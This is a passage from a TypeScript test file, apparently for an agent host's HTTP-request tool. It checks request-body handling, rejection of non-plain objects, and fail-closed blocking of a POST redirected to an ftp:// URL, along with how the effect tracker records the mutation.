        url: 'https://api.example.test/gateway',
        method: 'POST',
        body: [1, 2, 3],
      },
      intent: () => {},
      approveRequest: async () => {},
      fetchImpl: mockFetch,
      lookupImpl: publicLookup,
    });
    assert.equal(arrRes.status, 200);
    assert.deepEqual(JSON.parse(capturedBody ?? '[]'), [1, 2, 3]);

    // Non-plain objects (Date, Map, Buffer) must NOT be silently coerced into JSON.
    for (const nonPlain of [new Date(), new Map([['a', 1]]), Buffer.from('raw')]) {
      await assert.rejects(
        () =>
          executeHttpRequest({
            store,
            execution,
            rawInput: {
              url: 'https://api.example.test/gateway',
              method: 'POST',
              body: nonPlain,
            },
            intent: () => {},
            approveRequest: async () => {},
            fetchImpl: mockFetch,
            lookupImpl: publicLookup,
          }),
        (err: unknown) => err instanceof HostError && err.code === 'INVALID_TOOL_ARGUMENTS',
      );
    }

    // Post-intent redirect failure (hop 0 POST commits, hop 1 triggers WEB_URL_BLOCKED) MUST remain fail-closed.
    let intentCalled = false;
    let postCommitted = false;
    const redirectFetch: typeof fetch = (async () => {
      postCommitted = true;
      return new Response(null, {
        status: 302,
        headers: { location: 'ftp://blocked.example.test/target' },
      });
    }) as typeof fetch;
    const tracker = new EffectTracker();
    tracker.start('c-http-redirect', 'external_mutation', { deferCommitUntilFinish: true });
    let caughtRedirectErr: unknown;
    try {
      await executeHttpRequest({
        store,
        execution,
        rawInput: {
          url: 'https://api.example.test/mutate',
          method: 'POST',
          json: { write: true },
        },
        intent: () => {
          intentCalled = true;
        },
        approveRequest: async () => {},
        fetchImpl: redirectFetch,
        lookupImpl: publicLookup,
      });
    } catch (err) {
      if (intentCalled) markPostIntentToolError(err);
      caughtRedirectErr = err;
    }
    assert.equal(intentCalled, true);
    assert.equal(postCommitted, true);
    assert.ok(caughtRedirectErr instanceof HostError && caughtRedirectErr.code === 'WEB_URL_BLOCKED');
    assert.equal(isProvenPreExecutionToolError(caughtRedirectErr), false);
    tracker.finish('c-http-redirect', { unexecuted: isProvenPreExecutionToolError(caughtRedirectErr) });
    assert.equal(tracker.summary().completedExternalMutation, true);
  } finally {
    store.close();
    rmSync(root, { recursive: true, force: true });
  }
});
